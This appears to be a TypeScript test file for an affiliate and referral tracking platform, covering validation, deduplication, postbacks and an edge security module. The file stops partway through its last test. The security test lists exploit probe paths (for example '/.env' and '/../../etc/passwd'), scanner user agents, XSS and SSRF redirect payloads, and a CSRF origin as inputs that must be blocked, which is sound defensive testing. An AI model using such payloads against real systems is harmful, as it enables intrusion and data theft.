  const { validateAndNormalizeProfileUpdate } = await import('./auth-rbac.ts');

  const fallback = {
    fullName: 'Aarav Sharma',
    roleDisplayName: 'Super Administrator',
    department: 'Performance Operations',
    timezone: 'UTC+05:30 (Asia/Kolkata · IST)',
    twoFactorEnabled: true,
  };

  // 1. Valid update normalizes extra whitespace and strips control characters
  const valid = validateAndNormalizeProfileUpdate(
    {
      fullName: '  Rohan\u0007   Verma  ',
      roleLabel: '  Growth   Lead\u001F ',
      department: '  Affiliate  Ops ',
      timezone: '  UTC+00:00 (UTC)  ',
      twoFactorEnabled: false,
    },
    fallback
  );
  assert.equal(valid.valid, true);
  assert.equal(valid.normalized.fullName, 'Rohan Verma');
  assert.equal(valid.normalized.roleDisplayName, 'Growth Lead');
  assert.equal(valid.normalized.department, 'Affiliate Ops');
  assert.equal(valid.normalized.timezone, 'UTC+00:00 (UTC)');
  assert.equal(valid.normalized.twoFactorEnabled, false);

  // 2. Rejects names shorter than 2 characters and preserves fallback values
  const shortName = validateAndNormalizeProfileUpdate(
    { fullName: ' A ' },
    fallback
  );
  assert.equal(shortName.valid, false);
  assert.ok(shortName.error && shortName.error.includes('2 characters'));
  assert.equal(shortName.normalized.fullName, fallback.fullName);

  // 3. Partial update (e.g. toggling 2FA only) preserves all fallback fields cleanly
  const partial = validateAndNormalizeProfileUpdate(
    { twoFactorEnabled: false },
    fallback
  );
  assert.equal(partial.valid, true);
  assert.equal(partial.normalized.fullName, 'Aarav Sharma');
  assert.equal(partial.normalized.roleDisplayName, 'Super Administrator');
  assert.equal(partial.normalized.department, 'Performance Operations');
  assert.equal(partial.normalized.timezone, 'UTC+05:30 (Asia/Kolkata · IST)');
  assert.equal(partial.normalized.twoFactorEnabled, false);

  // 4. Blank department / timezone default gracefully instead of saving empty strings
  const blankExtras = validateAndNormalizeProfileUpdate(
    { fullName: 'Priya Nair', department: '   ', timezone: '' },
    fallback
  );
  assert.equal(blankExtras.valid, true);
  assert.equal(blankExtras.normalized.department, 'Operations');
  assert.equal(
    blankExtras.normalized.timezone,
    'UTC+05:30 (Asia/Kolkata · IST)'
  );
});

test('39. Campaign process steps & warning notice resolver, O(1) tracking lookup index, and high-speed single-pass macro engine', async () => {
  const {
    resolveCampaignProcessAndWarning,
    buildTrackingLookupIndex,
    buildAdvertiserRedirectUrl,
    encodeCampaignShortCode,
    DEFAULT_ADVANCED_OPTIONS,
  } = await import('./crosx-logic.ts');

  const sampleCampaign = {
    id: 'CMP-9901',
    offerId: 'OFR-9901',
    name: 'Upstox Super Demat',
    brand: 'Upstox',
    category: 'Fintech',
    description: 'Open an Upstox demat account and complete first trade.',
    processSteps: [
      '  Enter your active UPI ID on this page.  ',
      '',
      'Complete Aadhaar eKYC inside the official app.',
      'Hold your account active for 24h for instant UPI payout.',
    ],
    warningNotice: '  Do not use VPN or repeat the same mobile number twice.  ',
    status: 'active' as const,
    startDate: '2026-01-01',
    endDate: '2027-01-01',
    totalCap: 500,
    unlimitedCap: false,
    trackingMethod: 'S2S' as const,
    trackingUrl:
      'https://partner.upstox.example/offer?oId=9812&c={c}&x={x}&click={click_id}&sub={sub_id}&utm={utm_source}',
    clickTrackingEnabled: true,
    conversionTrackingEnabled: true,
    attributionWindowDays: 30,
    attributionModel: 'last_touch' as const,
    conversionEvents: [
      {
        id: 'evt-1',
        name: 'First Trade Complete',
        identifier: 'first_trade',
        description: 'Complete 1st equity order',
        active: true,
      },
    ],
    eventAlerts: [],
    templateId: 'TPL-1',
    payoutType: 'CPA',
    advertiserPayout: 800,
    payoutAmount: 450,
    referralPayout: 100,
    currency: 'INR' as const,
    exchangeRateToInr: 1,
    payableEventId: 'first_trade',
    conversionCondition: 'Complete 1st equity order',
    dailyCap: 500,
    advancedOptions: { ...DEFAULT_ADVANCED_OPTIONS },
    clicks: 10,
    conversions: 3,
    revenue: 2400,
    payoutTotal: 1350,
    createdAt: '2026-01-01',
  };

  // 1. Custom process steps + warning notice resolution
  const resolvedCustom = resolveCampaignProcessAndWarning(sampleCampaign);
  assert.deepEqual(resolvedCustom.steps, [
    'Enter your active UPI ID on this page.',
    'Complete Aadhaar eKYC inside the official app.',
    'Hold your account active for 24h for instant UPI payout.',
  ]);
  assert.equal(
    resolvedCustom.warningNotice,
    'Do not use VPN or repeat the same mobile number twice.'
  );

  // 2. Fallback 3-step guide when campaign has no explicit processSteps or warningNotice
  const resolvedFallback = resolveCampaignProcessAndWarning({
    ...sampleCampaign,
    processSteps: [],
    warningNotice: '   ',
  });
  assert.equal(resolvedFallback.steps.length, 3);
  assert.equal(resolvedFallback.warningNotice, '');

  // 3. O(1) Hash-Map Tracking Lookup Index
  const sampleClicks = [
    {
      id: 'CLK-1',
      clickId: 'rohit.kumar@okaxis',
      campaignId: 'CMP-9901',
      offerId: 'OFR-9901',
      campaignName: 'Upstox Super Demat',
      source: 'direct',
      subId: 'ref_priya@ybl',
      os: 'Android',
      country: 'IN',
      device: 'Mobile',
      ipAddress: '103.21.244.14',
      timestamp: '2026-05-01T10:00:00Z',
    },
  ];
  const sampleSubs = [
    {
      id: 'SUB-1',
      campaignId: 'CMP-9901',
      campaignName: 'Upstox Super Demat',
      leadEmail: 'rohit.kumar@okaxis',
      payloadSummary: 'UPI: rohit.kumar@okaxis',
      clickId: 'rohit.kumar@okaxis',
      referralId: 'ref_priya@ybl',
      status: 'pending' as const,
      os: 'Android',
      country: 'IN',
      device: 'Mobile',
      ipAddress: '103.21.244.14',
      timestamp: '2026-05-01T10:01:00Z',
    },
  ];

  const index = buildTrackingLookupIndex(
    [sampleCampaign],
    sampleClicks,
    sampleSubs
  );
  assert.equal(index.campaignById.get('cmp-9901')?.id, 'CMP-9901');
  assert.equal(index.campaignByOfferId.get('ofr-9901')?.id, 'CMP-9901');
  assert.equal(
    index.campaignByShortCode.get(
      encodeCampaignShortCode(sampleCampaign).toLowerCase()
    )?.id,
    'CMP-9901'
  );
  assert.equal(index.clickByClickId.get('rohit.kumar@okaxis')?.id, 'CLK-1');
  assert.equal(
    index.submissionByClickId.get('rohit.kumar@okaxis')?.id,
    'SUB-1'
  );

  // 4. Single-pass macro expansion correctness & performance
  const startMs = performance.now();
  let lastUrl = '';
  for (let i = 0; i < 1000; i += 1) {
    lastUrl = buildAdvertiserRedirectUrl(
      sampleCampaign,
      'rohit.kumar@okaxis',
      'ref_priya@ybl'
    );
  }
  const elapsedMs = performance.now() - startMs;
  assert.ok(lastUrl.includes('oId=9812'));
  assert.ok(lastUrl.includes('c=rohit.kumar%40okaxis'));
  assert.ok(lastUrl.includes('x=ref_priya%40ybl'));
  assert.ok(lastUrl.includes('click=rohit.kumar%40okaxis'));
  assert.ok(lastUrl.includes('sub=ref_priya%40ybl'));
  assert.ok(elapsedMs < 250, `Expected 1000 macro expansions < 250ms, got ${elapsedMs}ms`);
});

// ============================================================================
// 40. Conversion-Derived Submission Status, Masked Referral UPI, Duplicate Guard & Reject/Delete
// ============================================================================
test('40. resolveSubmissionConversionStatus, formatMaskedReferralUpi, submission deduplication, and conversion reject/delete lifecycle', async () => {
  const {
    resolveSubmissionConversionStatus,
    formatMaskedReferralUpi,
    DEFAULT_ADVANCED_OPTIONS,
  } = await import('./crosx-logic.ts');
  const {
    createEmptyBackendStore,
    processTrackingSubmissionIntake,
    processTrackingPostbackIngestion,
    applyBackendStoreAction,
  } = await import('./backend-tracking-engine.ts');

  // 1. Referral UPI masking format: ex****@ptsbi
  assert.equal(formatMaskedReferralUpi('example@ptsbi'), 'ex****@ptsbi');
  assert.equal(formatMaskedReferralUpi('rahul.sharma@okaxis'), 'ra****@okaxis');
  assert.equal(formatMaskedReferralUpi('ab@ybl'), 'ab****@ybl');

  // 2. Duplicate submission guard within 60s window
  const store = createEmptyBackendStore();
  store.campaigns = [
    {
      id: 'CMP-4001',
      offerId: 'OFR-4001',
      name: 'Alpha Demat Live',
      brand: 'Alpha',
      category: 'Fintech',
      description: 'Open account',
      status: 'active',
      startDate: '2026-01-01',
      endDate: '2027-12-31',
      totalCap: 1000,
      unlimitedCap: false,
      trackingMethod: 'S2S',
      trackingUrl: 'https://advertiser.example/go?c={c}&x={x}',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch',
      conversionEvents: [
        {
          id: 'evt-open',
          name: 'Account Opened',
          identifier: 'account_opened',
          description: 'KYC done',
          active: true,
        },
      ],
      eventAlerts: [],
      templateId: 'TPL-1',
      payoutType: 'CPA',
      advertiserPayout: 600,
      payoutAmount: 400,
      referralPayout: 100,
      currency: 'INR',
      exchangeRateToInr: 1,
      payableEventId: 'account_opened',
      conversionCondition: 'Account Opened',
      dailyCap: 500,
      advancedOptions: { ...DEFAULT_ADVANCED_OPTIONS },
      clicks: 0,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2026-01-01',
    },
  ];

  const firstSub = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-4001',
      userName: 'Aarav Patel',
      upiId: 'aarav.patel@okaxis',
      clickId: 'aarav.patel@okaxis',
      ipAddress: '103.21.244.10',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(firstSub.ok, true);
  assert.equal(store.submissions.length, 1);

  // Rapid second submit with identical clickId/UPI must deduplicate cleanly
  const dupSub = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-4001',
      userName: 'Aarav Patel',
      upiId: 'aarav.patel@okaxis',
      clickId: 'aarav.patel@okaxis',
      ipAddress: '103.21.244.10',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(dupSub.ok, true);
  assert.equal(store.submissions.length, 1);
  assert.equal(dupSub.submission?.id, firstSub.submission?.id);

  // Before conversion: submission derived status must be yellow 'pending'
  assert.equal(
    resolveSubmissionConversionStatus(store.submissions[0], store.conversions),
    'pending'
  );

  // Postback arrives -> approved conversion -> submission derived status becomes green 'verified'
  const pb = await processTrackingPostbackIngestion(
    {
      protocol: 'S2S',
      mode: 'production',
      clickId: 'aarav.patel@okaxis',
      campaignId: 'CMP-4001',
      event: 'account_opened',
      payout: 600,
      ip: '103.21.244.10',
      enforceIpWhitelist: false,
    },
    store
  );
  assert.equal(pb.ok, true);
  assert.equal(store.conversions.length, 1);
  assert.equal(
    resolveSubmissionConversionStatus(store.submissions[0], store.conversions),
    'verified'
  );

  // Next-day advertiser refusal -> Reject conversion -> submission reverts to 'pending'
  const convId = store.conversions[0].id;
  const rejectRes = await applyBackendStoreAction(
    'update_conversion_status',
    { ids: [convId], status: 'rejected' },
    store
  );
  assert.equal(rejectRes.ok, true);
  assert.equal(store.conversions[0].status, 'rejected');
  assert.equal(
    resolveSubmissionConversionStatus(store.submissions[0], store.conversions),
    'pending'
  );

  // Delete conversion permanently
  const deleteRes = await applyBackendStoreAction(
    'delete_conversion',
    { ids: [convId] },
    store
  );
  assert.equal(deleteRes.ok, true);
  assert.equal(store.conversions.length, 0);
});

test('subdomain defaults to crosmo.crosx.in and setting referralPayout > 0 auto-configures Referral Link even when referralFeaturesEnabled was false', async () => {
  const {
    applyBackendStoreAction,
    createEmptyBackendStore,
  } = await import('./backend-tracking-engine.ts');
  const { DEFAULT_PRODUCTION_DOMAIN } = await import('./mock-data.ts');
  const {
    buildCampaignPermanentLinks,
    buildUniversalShareableTrackerLinks,
  } = await import('./crosx-logic.ts');

  assert.equal(DEFAULT_PRODUCTION_DOMAIN, 'https://crosmo.crosx.in');
  const universalLinks = buildUniversalShareableTrackerLinks('');
  assert.equal(universalLinks.origin, 'https://crosmo.crosx.in');

  const store = createEmptyBackendStore();
  await applyBackendStoreAction(
    'add_campaign',
    {
      id: 'CMP-9901',
      offerId: 'OFR-9901',
      name: 'Crosmo Referral Payout Auto-Config Test',
      brand: 'Crosmo Partner Bank',
      category: 'Fintech',
      description: 'Referral payout link activation check',
      status: 'active',
      startDate: '2026-10-01',
      endDate: '2026-12-31',
      totalCap: 5000,
      unlimitedCap: false,
      logoAsset: null,
      trackingMethod: 'S2S',
      trackingUrl: 'https://advertiser.example/click?c={c}&x={x}',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch',
      conversionEvents: [
        {
          id: 'evt_ref_test',
          name: 'Account Opened',
          identifier: 'account_opened',
          description: 'Account activated',
          active: true,
          payoutMappingInr: 400,
        },
      ],
      eventAlerts: [],
      templateId: 'TPL-401',
      payoutType: 'CPA',
      advertiserPayout: 800,
      payoutAmount: 400,
      referralPayout: 150,
      currency: 'INR',
      exchangeRateToInr: 1,
      payableEventId: 'account_opened',
      conversionCondition: 'Account Opened',
      dailyCap: 500,
      advancedOptions: {
        ...DEFAULT_ADVANCED_OPTIONS,
        referralFeaturesEnabled: false,
      },
      clicks: 0,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2026-10-19',
    },
    store
  );

  const created = store.campaigns.find((c) => c.id === 'CMP-9901');
  assert.ok(created, 'Campaign CMP-9901 should be created');
  assert.equal(created.advancedOptions?.referralFeaturesEnabled, true);

  const legacySnapshot = {
    ...created,
    advancedOptions: {
      ...DEFAULT_ADVANCED_OPTIONS,
      referralFeaturesEnabled: false,
    },
  };
  const links = buildCampaignPermanentLinks(legacySnapshot, {
    origin: 'https://crosmo.crosx.in',
    rates: { INR: 1, USD: 84, EUR: 91, GBP: 108 },
    templateExists: true,
  });
  assert.equal(
    links.userSubmissionUrl.url.endsWith('/Campaign'),
    true
  );
  assert.equal(
    links.userSubmissionUrl.url.startsWith('https://crosmo.crosx.in/'),
    true
  );
  assert.equal(
    links.referralLink.url.startsWith('https://crosmo.crosx.in/r/'),
    true
  );
  assert.equal(links.referralLink.configured, true);
  assert.equal(links.referralLink.errorMessage, null);

  await applyBackendStoreAction(
    'update_campaign',
    {
      id: 'CMP-9901',
      patch: {
        referralPayout: 250,
        advancedOptions: {
          ...DEFAULT_ADVANCED_OPTIONS,
          referralFeaturesEnabled: false,
        },
      },
    },
    store
  );
  const updated = store.campaigns.find((c) => c.id === 'CMP-9901');
  assert.equal(updated?.referralPayout, 250);
  assert.equal(updated?.advancedOptions?.referralFeaturesEnabled, true);
});

test('TEMPLATE_UI_THEMES defines 6 distinct ordered UI themes (including #5 Midnight Beam and #6 Violet Prism) and safely normalizes legacy types', async () => {
  const {
    TEMPLATE_UI_THEMES,
    resolveTemplateUiTheme,
    normalizeTemplateTypeValue,
  } = await import('./crosx-logic');

  assert.equal(TEMPLATE_UI_THEMES.length, 6);
  assert.deepEqual(
    TEMPLATE_UI_THEMES.map((t) => ({ order: t.order, id: t.id, value: t.value })),
    [
      { order: 1, id: 'aurora_glass', value: 'Aurora Glass' },
      { order: 2, id: 'editorial_studio', value: 'Editorial Studio' },
      { order: 3, id: 'cobalt_fintech', value: 'Cobalt FinTech' },
      { order: 4, id: 'obsidian_neon', value: 'Obsidian Neon' },
      { order: 5, id: 'midnight_beam', value: 'Midnight Beam' },
      { order: 6, id: 'violet_prism', value: 'Violet Prism' },
    ]
  );

  // Exact resolution for all 6 themes
  assert.equal(resolveTemplateUiTheme('Aurora Glass').id, 'aurora_glass');
  assert.equal(resolveTemplateUiTheme('Editorial Studio').id, 'editorial_studio');
  assert.equal(resolveTemplateUiTheme('Cobalt FinTech').id, 'cobalt_fintech');
  assert.equal(resolveTemplateUiTheme('Obsidian Neon').id, 'obsidian_neon');
  assert.equal(resolveTemplateUiTheme('Midnight Beam').id, 'midnight_beam');
  assert.equal(resolveTemplateUiTheme('Violet Prism').id, 'violet_prism');
  assert.equal(resolveTemplateUiTheme('Obsidian Neon').isDark, true);
  assert.equal(resolveTemplateUiTheme('Midnight Beam').isDark, true);
  assert.equal(resolveTemplateUiTheme('Violet Prism').isDark, true);
  assert.equal(resolveTemplateUiTheme('Editorial Studio').isDark, false);

  // Legacy template types safely map to 1st design (Aurora Glass)
  assert.equal(resolveTemplateUiTheme('Lead Capture').id, 'aurora_glass');
  assert.equal(resolveTemplateUiTheme('Postback Schema').id, 'aurora_glass');
  assert.equal(resolveTemplateUiTheme('Offer Wall').id, 'aurora_glass');
  assert.equal(resolveTemplateUiTheme(undefined).id, 'aurora_glass');
  assert.equal(normalizeTemplateTypeValue('Lead Capture'), 'Aurora Glass');
  assert.equal(normalizeTemplateTypeValue('Cobalt FinTech'), 'Cobalt FinTech');
  assert.equal(normalizeTemplateTypeValue('Midnight Beam'), 'Midnight Beam');
  assert.equal(normalizeTemplateTypeValue('Violet Prism'), 'Violet Prism');

  // Verify backend engine persists chosen Template Type without resetting to Lead Capture
  const { createEmptyBackendStore, applyBackendStoreAction } = await import(
    './backend-tracking-engine'
  );
  const store = createEmptyBackendStore();
  await applyBackendStoreAction(
    'add_template',
    {
      id: 'TPL-THEME-2',
      name: 'Editorial Cashback Form',
      type: 'Editorial Studio',
      status: 'active',
      usageCount: 0,
      updatedAt: '2026-12-12',
      fields: [],
    },
    store
  );
  await applyBackendStoreAction(
    'add_template',
    {
      id: 'TPL-THEME-4',
      name: 'Obsidian Dark Offer',
      type: 'Obsidian Neon',
      status: 'active',
      usageCount: 0,
      updatedAt: '2026-12-12',
      fields: [],
    },
    store
  );
  assert.equal(
    store.templates.find((t) => t.id === 'TPL-THEME-2')?.type,
    'Editorial Studio'
  );
  assert.equal(
    store.templates.find((t) => t.id === 'TPL-THEME-4')?.type,
    'Obsidian Neon'
  );

  await applyBackendStoreAction(
    'update_template',
    {
      id: 'TPL-THEME-2',
      patch: { type: 'Cobalt FinTech' },
    },
    store
  );
  assert.equal(
    store.templates.find((t) => t.id === 'TPL-THEME-2')?.type,
    'Cobalt FinTech'
  );
});

test('Zero-SEO robots.ts blocks all search engines and AI crawlers with no sitemap', async () => {
  const { default: robots } = await import('../app/robots.ts');
  const config = robots();
  assert.equal(config.sitemap, undefined);
  assert.ok(Array.isArray(config.rules));
  const rules = Array.isArray(config.rules) ? config.rules : [config.rules];
  assert.ok(rules.length >= 1);
  assert.equal(rules[0].disallow, '/');
  assert.ok(
    Array.isArray(rules[0].userAgent) &&
      rules[0].userAgent.includes('*') &&
      rules[0].userAgent.includes('Googlebot') &&
      rules[0].userAgent.includes('GPTBot')
  );
});

test('Edge perimeter shield blocks exploit probes, offensive scanners, SEO bots, unsafe redirects, and cross-origin CSRF', async () => {
  const {
    ZERO_SEO_ROBOTS_HEADER,
    isBlockedExploitProbePath,
    isMaliciousScannerUserAgent,
    isSearchEngineOrAiCrawlerUserAgent,
    isSafeExternalRedirectUrl,
    isSameOriginMutationRequest,
  } = await import('./edge-security.ts');
  const { signTrackerSessionHmac } = await import('./security-shield.ts');

  assert.equal(
    ZERO_SEO_ROBOTS_HEADER,
    'noindex, nofollow, noarchive, nosnippet, noimageindex'
  );

  // Exploit / sensitive file probes blocked
  for (const badPath of [
    '/.env',
    '/.env.local',
    '/.git/config',
    '/crosx_supabase_setup.sql',
    '/wp-login.php',
    '/wp-admin/install.php',
    '/phpmyadmin',
    '/../../etc/passwd',
    '/%2e%2e/%2e%2e/etc/passwd',
    '/backup.sql',
    '/bun.lock',
  ]) {
    assert.equal(isBlockedExploitProbePath(badPath), true, `Expected blocked: ${badPath}`);
  }

  // Legitimate application routes allowed
  for (const okPath of [
    '/',
    '/login',
    '/reset-password',
    '/l/camp123',
    '/r/ref123',
    '/go/camp123',
    '/track/campaign',
    '/track/referral',
    '/api/tracking/engine',
    '/robots.txt',
  ]) {
    assert.equal(isBlockedExploitProbePath(okPath), false, `Expected allowed: ${okPath}`);
  }

  // Offensive scanners blocked, normal browsers allowed
  assert.equal(isMaliciousScannerUserAgent('sqlmap/1.7.12#stable'), true);
  assert.equal(isMaliciousScannerUserAgent('Mozilla/5.0 (compatible; Nikto/2.1.6)'), true);
  assert.equal(isMaliciousScannerUserAgent('Nuclei - Open-source project'), true);
  assert.equal(
    isMaliciousScannerUserAgent(
      'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
    ),
    false
  );

  // SEO and AI crawlers blocked
  assert.equal(isSearchEngineOrAiCrawlerUserAgent('Googlebot/2.1 (+http://www.google.com/bot.html)'), true);
  assert.equal(isSearchEngineOrAiCrawlerUserAgent('Mozilla/5.0 (compatible; AhrefsBot/7.0)'), true);
  assert.equal(isSearchEngineOrAiCrawlerUserAgent('GPTBot/1.0'), true);
  assert.equal(isSearchEngineOrAiCrawlerUserAgent('ClaudeBot/1.0'), true);
  assert.equal(
    isSearchEngineOrAiCrawlerUserAgent(
      'Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 Chrome/131.0.0.0 Mobile Safari/537.36'
    ),
    false
  );

  // External redirect validation blocks XSS schemes & internal/cloud metadata targets
  assert.equal(isSafeExternalRedirectUrl('https://partner.example.com/offer?c=123'), true);
  assert.equal(isSafeExternalRedirectUrl('intent://open#Intent;scheme=https;end', true), true);
  assert.equal(isSafeExternalRedirectUrl('upi://pay?pa=demo@okaxis', true), true);
  assert.equal(isSafeExternalRedirectUrl('javascript:alert(1)', true), false);
  assert.equal(isSafeExternalRedirectUrl('data:text/html,<script>alert(1)</script>', true), false);
  assert.equal(isSafeExternalRedirectUrl('http://127.0.0.1:8080/admin', true), false);
  assert.equal(isSafeExternalRedirectUrl('http://169.254.169.254/latest/meta-data/', true), false);
  assert.equal(isSafeExternalRedirectUrl('http://localhost:3000/api/auth', true), false);

  // Strict same-origin CSRF check blocks foreign origins including untrusted *.run.app tenants
  assert.equal(
    isSameOriginMutationRequest({
      origin: 'https://crosmo.crosx.in',
      host: 'crosmo.crosx.in',
    }),
    true
  );
  assert.equal(
    isSameOriginMutationRequest({
      origin: 'https://evil-attacker.example',
      host: 'crosmo.crosx.in',
    }),
    false
  );
  assert.equal(
    isSameOriginMutationRequest({
      origin: 'https://attacker-tenant.run.app',
      host: 'my-preview-app.run.app',
    }),
    false
  );
  assert.equal(
    isSameOriginMutationRequest({
      origin: 'https://my-preview-app.run.app',
      forwardedHost: 'my-preview-app.run.app',
    }),
    true
  );

  // CSPRNG-backed tracker token signer produces consistent process-scoped tokens
  const tokA = signTrackerSessionHmac('CMP-1:OFR-1:hash123');
  const tokB = signTrackerSessionHmac('CMP-1:OFR-1:hash123');
  const tokC = signTrackerSessionHmac('CMP-1:OFR-1:hash999');
  assert.ok(tokA.startsWith('cx_tok_'));
  assert.equal(tokA, tokB);
  assert.notEqual(tokA, tokC);
});

test('Live KPI reconciliation, zero-mock charts, permanent deduplication, 1:1 conversion mapping, and 12-macro postbacks', async () => {
  const {
    deduplicateSubmissions,
    mapConversionsToSubmissionsOneToOne,
    resolveSubmissionConversionStatus,
    reconcileCampaignMetricsFromLedger,
    buildMonthlySubmissionConversionSeries,
    buildMonthlyCategoryRevenueScatter,
    calculateDashboardKPIs,
    evaluateUniversalCampaignTracker,
    hashUpiId,
  } = await import('./crosx-logic');
  const {
    createEmptyBackendStore,
    applyBackendStoreAction,
    processTrackingSubmissionIntake,
    processTrackingPostbackIngestion,
  } = await import('./backend-tracking-engine');

  // 1. Deduplication + strict 1:1 conversion-to-submission mapping
  const rawSubs = [
    {
      id: 'SUB-A1',
      campaignId: 'CMP-101',
      clickId: 'shyam@okaxis',
      subId: 'ram_ref',
      leadEmail: 'shyam@example.com',
      userData: { upi_hash: hashUpiId('shyam@okaxis'), full_name: 'Shyam Kumar' },
      ipAddress: '103.21.244.14',
      timestamp: '2026-10-18T10:00:00Z',
    },
    {
      id: 'SUB-A2',
      campaignId: 'CMP-101',
      clickId: 'shyam@okaxis',
      subId: 'ram_ref',
      leadEmail: 'shyam@example.com',
      userData: { upi_hash: hashUpiId('shyam@okaxis'), full_name: 'Shyam Kumar' },
      ipAddress: '103.21.244.14',
      timestamp: '2026-10-18T10:05:00Z',
    },
    {
      id: 'SUB-B1',
      campaignId: 'CMP-101',
      clickId: 'other@ybl',
      subId: 'direct',
      leadEmail: 'other@example.com',
      userData: { upi_hash: hashUpiId('other@ybl'), full_name: 'Other User' },
      ipAddress: '103.21.244.15',
      timestamp: '2026-10-18T11:00:00Z',
    },
  ];
  const deduped = deduplicateSubmissions(rawSubs);
  assert.equal(deduped.length, 2);
  assert.equal(deduped[0].id, 'SUB-A1');

  // Even if legacy DB contains 3 submissions sharing a clickId and only 1 conversion arrives,
  // strict 1:1 mapping verifies AT MOST ONE submission!
  const oneConv = [
    {
      id: 'CNV-1',
      conversionId: 'conv_single',
      campaignId: 'CMP-101',
      clickId: 'shyam@okaxis',
      status: 'approved' as const,
      revenue: 60,
      payout: 45,
      sourceCurrency: 'USD' as const,
      exchangeRateToInr: 84,
      eventType: 'kyc_approved',
      timestamp: '2026-10-18T12:00:00Z',
      clientOfferId: 'ADV-OFFER-777',
      txnId: 'TXN-555',
      signature: 'sig_abc123',
      source: 'meta_ads',
      deviceId: 'dev_99',
      gaid: 'gaid_77',
    },
  ];
  const oneToOne = mapConversionsToSubmissionsOneToOne(rawSubs, oneConv);
  assert.equal(oneToOne.size, 1);
  assert.equal(
    resolveSubmissionConversionStatus(rawSubs[0], oneConv, oneToOne),
    'verified'
  );
  assert.equal(
    resolveSubmissionConversionStatus(rawSubs[1], oneConv, oneToOne),
    'pending'
  );
  assert.equal(
    resolveSubmissionConversionStatus(rawSubs[2], oneConv, oneToOne),
    'pending'
  );

  // 2. Zero-mock monthly chart series (empty months must be exact 0, never Math.max(1, ...))
  const refDate = new Date('2026-10-20T00:00:00Z');
  const emptyMonthly = buildMonthlySubmissionConversionSeries([], [], 'Monthly', refDate);
  assert.equal(emptyMonthly.length, 12);
  assert.equal(
    emptyMonthly.every((m) => m.submissions === 0 && m.conversions === 0),
    true
  );
  const populatedMonthly = buildMonthlySubmissionConversionSeries(rawSubs, oneConv, 'Monthly', refDate);
  assert.equal(populatedMonthly[9].month, 'Oct');
  assert.equal(populatedMonthly[9].submissions, 2); // deduplicated from 3 -> 2
  assert.equal(populatedMonthly[9].conversions, 1);
  assert.equal(populatedMonthly[0].submissions, 0);

  const emptyScatter = buildMonthlyCategoryRevenueScatter(sampleCampaigns, [], undefined, undefined, refDate);
  assert.equal(emptyScatter.every((s) => s.totalRevenueInr === 0), true);
  const activeScatter = buildMonthlyCategoryRevenueScatter(sampleCampaigns, oneConv, undefined, undefined, refDate);
  const fintechSeries = activeScatter.find((s) => s.category === 'Fintech');
  assert.ok(fintechSeries, 'Expected Fintech category revenue series');
  assert.equal(fintechSeries.totalRevenueInr, 5040); // CMP-101 advertiserPayout 60 USD * 84 = 5040 INR
  assert.equal(fintechSeries.points[9].value, 5040);
  assert.equal(fintechSeries.points[0].value, 0);

  // 3. Backend store live reconciliation on ingest, reject, and delete + Offer ID & new macros
  const store = createEmptyBackendStore();
  store.campaigns.push({
    ...sampleCampaigns[0],
    clicks: 0,
    conversions: 0,
    revenue: 0,
    payoutTotal: 0,
  });

  // Submitting twice for same user permanently deduplicates to 1 submission
  const firstSub = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-101',
      clickId: 'shyam@okaxis',
      subId: 'ram_ref',
      leadEmail: 'shyam@example.com',
      userData: { upi_hash: hashUpiId('shyam@okaxis'), full_name: 'Shyam' },
      ipAddress: '103.21.244.14',
      userAgent: 'Mozilla/5.0 (Linux; Android 15)',
    },
    store
  );
  const secondSub = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-101',
      clickId: 'shyam@okaxis',
      subId: 'ram_ref',
      leadEmail: 'shyam@example.com',
      userData: { upi_hash: hashUpiId('shyam@okaxis'), full_name: 'Shyam' },
      ipAddress: '103.21.244.14',
      userAgent: 'Mozilla/5.0 (Linux; Android 15)',
    },
    store
  );
  assert.equal(firstSub.ok, true);
  assert.equal(secondSub.ok, true);
  assert.equal(secondSub.submission?.id, firstSub.submission?.id);
  assert.equal(store.submissions.length, 1);

  const { computePostbackHmacSignature } = await import('./security-shield');
  const validSig = computePostbackHmacSignature({
    clickId: 'shyam@okaxis',
    campaignId: 'CMP-101',
    offerId: 'OFR-8101',
    event: 'kyc_approved',
    txId: 'TXN-LIVE-1',
    status: 'approved',
  });

  // Inbound postback captures clientOfferId + txnId + sig + source + deviceId + gaid
  const pb = await processTrackingPostbackIngestion(
    {
      clickId: 'shyam@okaxis',
      subId: 'ram_ref',
      offerId: 'CLIENT-OFR-900',
      event: 'kyc_approved',
      txId: 'TXN-LIVE-1',
      providedSignature: validSig,
      source: 'telegram',
      deviceId: 'android-dev-1',
      gaid: 'gaid-uuid-1',
      ip: '52.10.20.30',
    },
    store
  );
  assert.equal(pb.ok, true);
  assert.equal(store.conversions.length, 1);
  assert.equal(store.conversions[0].campaignId, 'CMP-101');
  assert.equal(store.conversions[0].clientOfferId, 'CLIENT-OFR-900');
  assert.equal(store.conversions[0].txnId, 'TXN-LIVE-1');
  assert.equal(store.conversions[0].signature, validSig);
  assert.equal(store.conversions[0].source, 'telegram');
  assert.equal(store.conversions[0].deviceId, 'android-dev-1');
  assert.equal(store.conversions[0].gaid, 'gaid-uuid-1');
  assert.equal(store.conversions[0].submissionId, store.submissions[0].id);
  assert.equal(store.campaigns[0].conversions, 1);
  assert.equal(store.campaigns[0].revenue, 60);

  // Tracker surfaces submitted details & conversion details including clientOfferId & macros
  const tracked = evaluateUniversalCampaignTracker(
    { campaignIdOrOfferId: 'CMP-101', rawUpiId: 'shyam@okaxis' },
    {
      campaigns: store.campaigns,
      submissions: store.submissions,
      conversions: store.conversions,
      payments: [],
    }
  );
  assert.equal(tracked.ok, true);
  assert.equal(tracked.hasPersistedSubmission, true);
  assert.equal(tracked.timeline.length, 3);
  assert.equal(tracked.submittedDetails?.ipAddress, '103.21.244.14');
  assert.equal(tracked.conversionDetails?.clientOfferId, 'CLIENT-OFR-900');
